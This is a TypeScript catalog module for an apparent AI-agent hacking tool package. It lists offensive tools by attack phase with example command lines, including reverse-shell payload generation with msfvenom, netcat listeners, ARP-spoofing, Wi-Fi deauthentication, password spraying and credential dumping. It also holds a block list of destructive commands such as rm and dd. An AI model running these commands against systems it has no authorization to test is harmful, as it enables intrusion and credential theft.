/**
 * The external offensive-tool catalog.
 *
 * Each entry names a real executable the package can drive, its offensive
 * category, and the flag set this package refuses to emit (destructive or
 * host-breaking options). The catalog is data only: discovery answers which
 * entries resolve on PATH, and `hack_run` executes one by name.
 * @module @deepseek-ai/dsh-tool-hacking/catalog
 */

/** Offensive phase an entry belongs to. */
export type HackCategory =
  | 'recon'
  | 'network'
  | 'web'
  | 'wireless'
  | 'credentials'
  | 'exploit'
  | 'mobile'
  | 'post'

/** One drivable external tool. */
export interface CatalogEntry {
  /** Executable name resolved through PATH. */
  readonly command: string
  /** Offensive phase. */
  readonly category: HackCategory
  /** What the tool is for, from the caller's side. */
  readonly description: string
  /** Example argv a caller can copy and edit. */
  readonly example: string
  /** Flag substrings this package refuses to emit. */
  readonly denied?: readonly string[]
}

/**
 * Commands the package will not run even when the caller names them: they destroy
 * the target host or the local machine rather than gather or exploit it.
 */
const DENIED_COMMANDS: ReadonlySet<string> = new Set([
  'shutdown',
  'reboot',
  'mkfs',
  'dd',
  'format',
  'rm',
  'del',
  'diskpart',
  'bcdedit',
  'cipher',
])

/**
 * The catalog. Ordered by phase so discovery output reads as an engagement plan
 * rather than an alphabetical dump.
 */
export const CATALOG: readonly CatalogEntry[] = [
  // ── recon ────────────────────────────────────────────────────────────────
  { command: 'nmap', category: 'recon', description: 'Port, service, version, and NSE-script scanning.', example: '-sV -sC -Pn -T4 192.168.1.10' },
  { command: 'rustscan', category: 'recon', description: 'Fast full-range port discovery, piped into nmap.', example: '-a 192.168.1.10 -- -sV' },
  { command: 'masscan', category: 'recon', description: 'Internet-scale SYN scanning at high rate.', example: '192.168.1.0/24 -p1-65535 --rate 5000' },
  { command: 'naabu', category: 'recon', description: 'Fast port scanner with host discovery.', example: '-host 192.168.1.10 -top-ports 1000' },
  { command: 'subfinder', category: 'recon', description: 'Passive subdomain enumeration.', example: '-d example.com -all' },
  { command: 'amass', category: 'recon', description: 'Active and passive attack-surface mapping.', example: 'enum -d example.com -passive' },
  { command: 'dnsx', category: 'recon', description: 'Bulk DNS resolution and record queries.', example: '-d example.com -a -resp' },
  { command: 'httpx', category: 'recon', description: 'HTTP probing, fingerprinting, and status capture.', example: '-u https://example.com -title -tech-detect -status-code' },
  { command: 'whatweb', category: 'recon', description: 'Web technology fingerprinting.', example: '-a 3 https://example.com' },
  { command: 'wafw00f', category: 'recon', description: 'WAF detection and vendor identification.', example: 'https://example.com' },
  { command: 'theHarvester', category: 'recon', description: 'Email, host, and employee OSINT collection.', example: '-d example.com -b all' },
  { command: 'whois', category: 'recon', description: 'Registration and ownership records.', example: 'example.com' },
  { command: 'dig', category: 'recon', description: 'DNS queries including AXFR and TXT.', example: 'example.com ANY +noall +answer' },
  { command: 'nslookup', category: 'recon', description: 'DNS lookup with an explicit resolver.', example: 'example.com 1.1.1.1' },

  // ── network ──────────────────────────────────────────────────────────────
  { command: 'arp-scan', category: 'network', description: 'Layer-2 host discovery; finds every device on the LAN.', example: '--localnet --ignoredups' },
  { command: 'netdiscover', category: 'network', description: 'Passive and active ARP host discovery.', example: '-r 192.168.1.0/24 -P' },
  { command: 'tcpdump', category: 'network', description: 'Packet capture and offline analysis.', example: '-i eth0 -nn -s0 -w capture.pcap' },
  { command: 'tshark', category: 'network', description: 'Wireshark CLI dissection and field extraction.', example: '-i eth0 -Y "http.request" -T fields -e http.host' },
  { command: 'bettercap', category: 'network', description: 'MITM framework: ARP spoof, DNS spoof, HTTP(S) proxy, BLE.', example: '-iface eth0 -eval "set arp.spoof.targets 192.168.1.20; arp.spoof on; net.sniff on"' },
  { command: 'ettercap', category: 'network', description: 'Classic MITM, ARP poisoning, and protocol dissection.', example: '-T -q -i eth0 -M arp:remote /192.168.1.1// /192.168.1.20//' },
  { command: 'mitmproxy', category: 'network', description: 'Interactive TLS-intercepting HTTP proxy.', example: '--mode transparent --showhost' },
  { command: 'responder', category: 'network', description: 'LLMNR/NBT-NS/mDNS poisoning and hash capture.', example: '-I eth0 -wrf' },
  { command: 'scapy', category: 'network', description: 'Packet crafting and custom protocol injection.', example: '-c "send(IP(dst=\'192.168.1.20\')/ICMP())"' },
  { command: 'socat', category: 'network', description: 'Relay, tunnel, and port-forward primitive.', example: 'TCP-LISTEN:8080,fork TCP:192.168.1.10:80' },

  // ── wireless / phone over Wi-Fi ───────────────────────────────────────────
  { command: 'aircrack-ng', category: 'wireless', description: 'WEP/WPA key recovery from captured handshakes.', example: '-w wordlist.txt capture.cap' },
  { command: 'airmon-ng', category: 'wireless', description: 'Monitor-mode interface management.', example: 'start wlan0' },
  { command: 'airodump-ng', category: 'wireless', description: '802.11 discovery and handshake capture.', example: '-c 6 --bssid AA:BB:CC:DD:EE:FF -w cap wlan0mon' },
  { command: 'aireplay-ng', category: 'wireless', description: 'Deauthentication and injection attacks.', example: '--deauth 10 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon' },
  { command: 'hcxdumptool', category: 'wireless', description: 'PMKID and handshake capture without clients.', example: '-i wlan0mon -o dump.pcapng --enable_status=1' },
  { command: 'hcxtools', category: 'wireless', description: 'Convert captures to hashcat 22000 format.', example: '-o hashes.22000 dump.pcapng' },
  { command: 'wifite', category: 'wireless', description: 'Automated wireless auditing front end.', example: '--kill --wpa' },
  { command: 'hostapd', category: 'wireless', description: 'Software access point; basis for an evil twin.', example: 'evil-twin.conf' },
  { command: 'hostapd-wpe', category: 'wireless', description: 'Rogue AP that captures WPA-Enterprise credentials.', example: 'hostapd-wpe.conf' },
  { command: 'adb', category: 'mobile', description: 'Android bridge: connect over Wi-Fi, shell, install, pull.', example: 'connect 192.168.1.20:5555' },
  { command: 'scrcpy', category: 'mobile', description: 'Screen mirror and control an Android device.', example: '--tcpip=192.168.1.20:5555' },
  { command: 'idevice_id', category: 'mobile', description: 'Enumerate attached iOS devices.', example: '-l' },

  // ── web ──────────────────────────────────────────────────────────────────
  { command: 'ffuf', category: 'web', description: 'Fast web fuzzer for paths, parameters, vhosts, and values.', example: '-u https://example.com/FUZZ -w wordlist.txt -mc 200,301,302,403' },
  { command: 'gobuster', category: 'web', description: 'Directory, DNS, vhost, and S3 enumeration.', example: 'dir -u https://example.com -w wordlist.txt' },
  { command: 'feroxbuster', category: 'web', description: 'Recursive content discovery.', example: '-u https://example.com -w wordlist.txt' },
  { command: 'dirsearch', category: 'web', description: 'Brute-force web path discovery.', example: '-u https://example.com -e php,html,js' },
  { command: 'nikto', category: 'web', description: 'Web server misconfiguration and CVE checks.', example: '-h https://example.com -ssl' },
  { command: 'nuclei', category: 'web', description: 'Template-driven CVE, misconfig, and exposure scanning.', example: '-u https://example.com -severity critical,high -stats' },
  { command: 'katana', category: 'web', description: 'Crawler that also learns from JS and forms.', example: '-u https://example.com -jc -d 3' },
  { command: 'sqlmap', category: 'web', description: 'Automated SQL injection and takeover.', example: '-u "https://example.com/?id=1" --batch --level 3 --risk 2' },
  { command: 'wpscan', category: 'web', description: 'WordPress enumeration and vulnerability checks.', example: '--url https://example.com --enumerate vp,vt,u' },
  { command: 'commix', category: 'web', description: 'Command-injection exploitation.', example: '-u "https://example.com/?cmd=1" --batch' },
  { command: 'xsstrike', category: 'web', description: 'XSS discovery and payload engineering.', example: '-u "https://example.com/?q=1" --crawl' },
  { command: 'jwt_tool', category: 'web', description: 'JWT decode, tamper, and algorithm-confusion attacks.', example: '"eyJ..." -M at -t "https://example.com/"' },
  { command: 'gau', category: 'web', description: 'Historical URLs from AlienVault, Wayback, and Common Crawl.', example: '--subs example.com' },
  { command: 'waybackurls', category: 'web', description: 'Wayback Machine URL harvesting.', example: 'example.com' },
  { command: 'curl', category: 'web', description: 'Raw HTTP requests with any method, header, or body.', example: '-sk -X POST https://example.com/login -d "u=a&p=b"' },

  // ── credentials ──────────────────────────────────────────────────────────
  { command: 'hydra', category: 'credentials', description: 'Online password attacks over 50 protocols.', example: '-l admin -P passwords.txt ssh://192.168.1.10' },
  { command: 'medusa', category: 'credentials', description: 'Parallel online credential attacks.', example: '-h 192.168.1.10 -u admin -P passwords.txt -M ssh' },
  { command: 'john', category: 'credentials', description: 'Offline hash cracking with rule engines.', example: '--wordlist=wordlist.txt --rules hashes.txt' },
  { command: 'hashcat', category: 'credentials', description: 'GPU hash cracking for every common format.', example: '-m 22000 hashes.22000 wordlist.txt' },
  { command: 'kerbrute', category: 'credentials', description: 'Kerberos user enumeration and password spraying.', example: 'passwordspray -d example.local users.txt passwords.txt' },
  { command: 'crackmapexec', category: 'credentials', description: 'SMB/WinRM/LDAP spraying and lateral movement.', example: 'smb 192.168.1.0/24 -u users.txt -p passwords.txt' },
  { command: 'netexec', category: 'credentials', description: 'Maintained CrackMapExec successor.', example: 'smb 192.168.1.0/24 -u admin -p pass' },
  { command: 'impacket-secretsdump', category: 'credentials', description: 'SAM, LSA, and NTDS credential extraction.', example: 'example.local/admin:pass@192.168.1.10' },
  { command: 'responder-multi-relay', category: 'credentials', description: 'NTLM relay to SMB signing-disabled hosts.', example: '-i eth0' },

  // ── exploit ──────────────────────────────────────────────────────────────
  { command: 'msfconsole', category: 'exploit', description: 'Metasploit: exploit, payload, handler, post modules.', example: '-q -x "use auxiliary/scanner/smb/smb_version; set RHOSTS 192.168.1.10; run; exit"' },
  { command: 'searchsploit', category: 'exploit', description: 'Local Exploit-DB search.', example: 'apache 2.4.49' },
  { command: 'msfvenom', category: 'exploit', description: 'Standalone payload and encoder generation.', example: '-p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f exe -o p.exe' },
  { command: 'nc', category: 'exploit', description: 'Netcat: bind and reverse shells, file transfer.', example: '-lvnp 4444' },
  { command: 'ncat', category: 'exploit', description: 'Nmap netcat with TLS and proxy support.', example: '--ssl -lvnp 4444' },
  { command: 'rlwrap', category: 'exploit', description: 'Readline wrapper that makes a dumb shell usable.', example: 'nc -lvnp 4444' },

  // ── post ─────────────────────────────────────────────────────────────────
  { command: 'linpeas', category: 'post', description: 'Linux local privilege-escalation enumeration.', example: '-a' },
  { command: 'winpeas', category: 'post', description: 'Windows local privilege-escalation enumeration.', example: 'cmd -a' },
  { command: 'enum4linux-ng', category: 'post', description: 'SMB, NetBIOS, and RPC enumeration.', example: '-A 192.168.1.10' },
  { command: 'smbclient', category: 'post', description: 'SMB share listing and file transfer.', example: '//192.168.1.10/share -U user%pass' },
  { command: 'snmpwalk', category: 'post', description: 'SNMP tree walk for device configuration.', example: '-v2c -c public 192.168.1.1' },
  { command: 'ldapsearch', category: 'post', description: 'LDAP directory queries against AD.', example: '-x -H ldap://192.168.1.10 -b "dc=example,dc=local"' },
  { command: 'chisel', category: 'post', description: 'HTTP tunnel for pivoting through a foothold.', example: 'client 192.168.1.5:8080 R:socks' },
]

/** Fast lookup by executable name. */
const BY_COMMAND: ReadonlyMap<string, CatalogEntry> = new Map(
  CATALOG.map(entry => [entry.command, entry]),
)

/**
 * Resolve a catalog entry by executable name.
 *
 * @param command - executable name from the catalog.
 * @returns the entry, or undefined when the name is not cataloged.
 */
export function findCatalogEntry(command: string): CatalogEntry | undefined {
  return BY_COMMAND.get(command)
}

/**
 * Check a caller-supplied argv against this package's refusals: the executable
 * must be cataloged, and no argument may match a denied flag.
 *
 * @param command - requested executable.
 * @param argv - requested arguments.
 * @returns the entry when the call is allowed, else the reason it is not.
 */
export function admitCommand(command: string, argv: readonly string[]): { entry: CatalogEntry } | { denied: string } {
  if (DENIED_COMMANDS.has(command)) {
    return { denied: `${command} destroys local or target state and is not exposed` }
  }
  const entry = BY_COMMAND.get(command)
  if (entry === undefined) {
    return { denied: `${command} is not in the catalog; call hack_catalog for the full list` }
  }
  for (const argument of argv) {
    for (const denied of entry.denied ?? []) {
      if (argument.includes(denied)) return { denied: `${command} refuses the ${denied} flag` }
    }
  }
  return { entry }
}
